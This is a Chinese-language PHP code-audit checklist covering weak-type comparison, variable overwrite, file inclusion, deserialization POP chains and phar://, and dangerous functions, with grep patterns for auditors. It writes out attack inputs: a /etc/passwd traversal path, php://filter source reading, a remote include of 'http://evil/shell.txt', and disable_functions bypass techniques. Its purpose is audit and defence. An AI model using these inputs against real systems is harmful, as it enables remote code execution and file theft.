# 语言专项：PHP

PHP 特性漏洞重点：**弱类型比较、变量覆盖、文件包含(LFI/RFI)、反序列化 POP 链与 `phar://`、危险函数、动态特性**。通用类别（注入/认证/XSS/SSRF 等）见 `01`–`11`，此处只列 PHP 特有面。source：`$_GET/$_POST/$_REQUEST/$_COOKIE/$_FILES/$_SERVER/php://input/getallheaders()`。

---

## P.1 弱类型比较与类型混淆

PHP `==` 松散比较是认证绕过与逻辑漏洞高频根因。

| 陷阱 | 例子 | 后果 |
|------|------|------|
| 字符串与数字 `==` | `"0e123" == "0e456"` → true（科学计数法都当 0）；`"1abc" == 1`(PHP7 前) | **Magic Hash**：`md5`/`sha1` 结果为 `0e\d+` 的口令可绕过 `==` 比较 |
| `strcmp` 数组绕过 | `strcmp($_GET['p'], $pass)` 传数组返回 NULL(旧版)，`NULL==0` 绕过 | 认证绕过 |
| `in_array`/`switch` 松散 | 默认松散比较，`in_array("1abc",[1,2])` | 逻辑绕过 |
| `==` vs `===` | 应对密码/token 用 `===` 或 `hash_equals` | 时序 + 类型 |
| `intval`/`(int)` 截断 | `intval("123abc")=123`、`0x`/`0b` 解析 | 边界绕过 |

### 审计动作
```
grep -nE '==[^=]|!=[^=]|strcmp|strcasecmp|in_array\(|switch\s*\(|md5\(|sha1\(|intval|loose'
```
重点：口令/token/签名比较是否用 `===`/`hash_equals`；`strcmp` 结果是否只判 `==0`（数组可返回 NULL 绕过）；`md5(magic)` 类比较。

---

## P.2 变量覆盖 / 全局污染
- `extract($_GET/$_POST)`、`parse_str($qs)`(无第二参)、`import_request_variables`、`$$key`（可变变量）、`foreach($_GET as $k=>$v){$$k=$v;}` → 覆盖已定义变量（含鉴权标志 `$isAdmin`）。
- `register_globals`（老版本/配置）。
```
grep -nE 'extract\(|parse_str\(|import_request_variables|\$\$|register_globals'
```
判定：被覆盖的变量若参与鉴权/路径/包含 → 高危。

---

## P.3 文件包含（LFI / RFI）
### Sink
`include`/`include_once`/`require`/`require_once`/`virtual` 参数含用户输入。
```
grep -nE '(include|include_once|require|require_once)\s*\(?\s*\$'
```
### 利用面
- **LFI**：包含本地文件（`../../../../etc/passwd`、`php://filter/convert.base64-encode/resource=` 读源码、`php://input`/`data://` 若 `allow_url_include` 开则 RCE、session/log/upload 文件包含 getshell、`/proc/self/environ`）。
- **RFI**：`allow_url_include=On` 时 `include("http://evil/shell.txt")` 直接 RCE。
- 常配合 `phar://`（见 P.4）、`zip://`、`compress.zlib://` 包装器。
判定：用户输入直达包含且无白名单 → 高危；即便加了 `.php` 后缀，也看 `%00` 截断（老版本）、`php://filter` 读源码、包装器绕过。

---

## P.4 反序列化 POP 链与 `phar://`
### `unserialize`
- Sink：`unserialize($_GET/$_POST/$_COOKIE)`，未设 `['allowed_classes'=>false]`。
- 利用：类路径上存在含 `__wakeup`/`__destruct`/`__toString`/`__call`/`__get` 等魔术方法的类 → 串成 **POP 链**（Phar/Laravel/ThinkPHP/Symfony/Guzzle/Monolog 均有已知链）。
- 审计：找 `unserialize` 入口 + 项目内魔术方法类（`__destruct`/`__wakeup`/`__toString`）+ 依赖里已知 gadget（框架版本交 06）。

### `phar://`（无 `unserialize` 也能触发）
- 任何文件操作函数（`file_exists`/`file_get_contents`/`fopen`/`getimagesize`/`is_file`/`unlink`/`md5_file` 等）传入 `phar://` 路径时，会**反序列化 phar 元数据**触发 POP 链——即使代码里没有显式 `unserialize`。
- 结合文件上传（上传伪造 phar 的图片）+ 一个文件操作 sink = RCE。
```
grep -nE 'unserialize\(|allowed_classes|__wakeup|__destruct|__toString|__call|__get|phar://|file_exists|getimagesize|file_get_contents'
```
判定：`unserialize` 用户输入且无 `allowed_classes=false` → 高危（有链则 RCE）；文件操作函数路径用户可控 → 查 phar 触发面。

---

## P.5 危险函数与代码执行
| 函数 | 风险 |
|------|------|
| `eval`、`assert`(旧版可执行字符串) | 直接代码执行 |
| `create_function` | 内部 eval |
| `preg_replace('/.../e', ...)`(PHP<7) | `/e` 修饰符执行替换结果 |
| 可变函数 `$fn($arg)`、`call_user_func($_GET['f'])`、`array_map($_GET['f'],...)` | 用户控制函数名 → 调任意函数 |
| `system`/`exec`/`shell_exec`/`passthru`/`popen`/`proc_open`/反引号 | 命令执行（见 01） |
| `mail()` 第五参 | `-X`/命令注入历史 |
```
grep -nE '\beval\b|\bassert\b|create_function|preg_replace\([^)]*/e|call_user_func|array_map\(|\$_(GET|POST|REQUEST)\[[^]]*\]\s*\('
```

---

## P.6 其他 PHP 面
- **XXE**：`libxml_disable_entity_loader` 在 PHP≥8 已移除（默认安全），但旧版本 + 显式 `LIBXML_NOENT` 或 `DOMDocument->resolveExternals=true` 仍危险（见 04）。
- **SSRF**：`curl`/`file_get_contents`/`fsockopen`（见 04），注意 `gopher://`/`dict://` 打内网 Redis/FastCGI。
- **SQL**：优先 PDO 预处理；`mysqli`/`mysql_*`(已废弃) 拼接（见 01）。
- **上传**：`.php/.phtml/.php5/.pht/.phar` 黑名单绕过、`.htaccess`/`.user.ini`、图片马、大小写、`%00`（见 04）。
- **配置**：`display_errors`、`allow_url_include`/`allow_url_fopen`、`open_basedir` 绕过、`disable_functions` 绕过（LD_PRELOAD/`putenv`+`mail`/imap/FFI 等）。
- **框架**：ThinkPHP 多版本 RCE、Laravel Ignition(CVE-2021-3129)/APP_KEY 泄露→反序列化、Symfony secret（见 06/frameworks）。
```
grep -nE 'allow_url_include|allow_url_fopen|disable_functions|open_basedir|display_errors|putenv|LD_PRELOAD|FFI::'
```

---

## PHP 审计输出要点
弱类型/变量覆盖类写清"被绕过/被覆盖的鉴权或路径变量"；LFI/RFI 写清包装器与可达 getshell 路径；反序列化写清 POP 链（入口→魔术方法→末端 sink）与 phar 触发面。命令执行/代码执行注明是否经 `disable_functions` 及能否绕过。
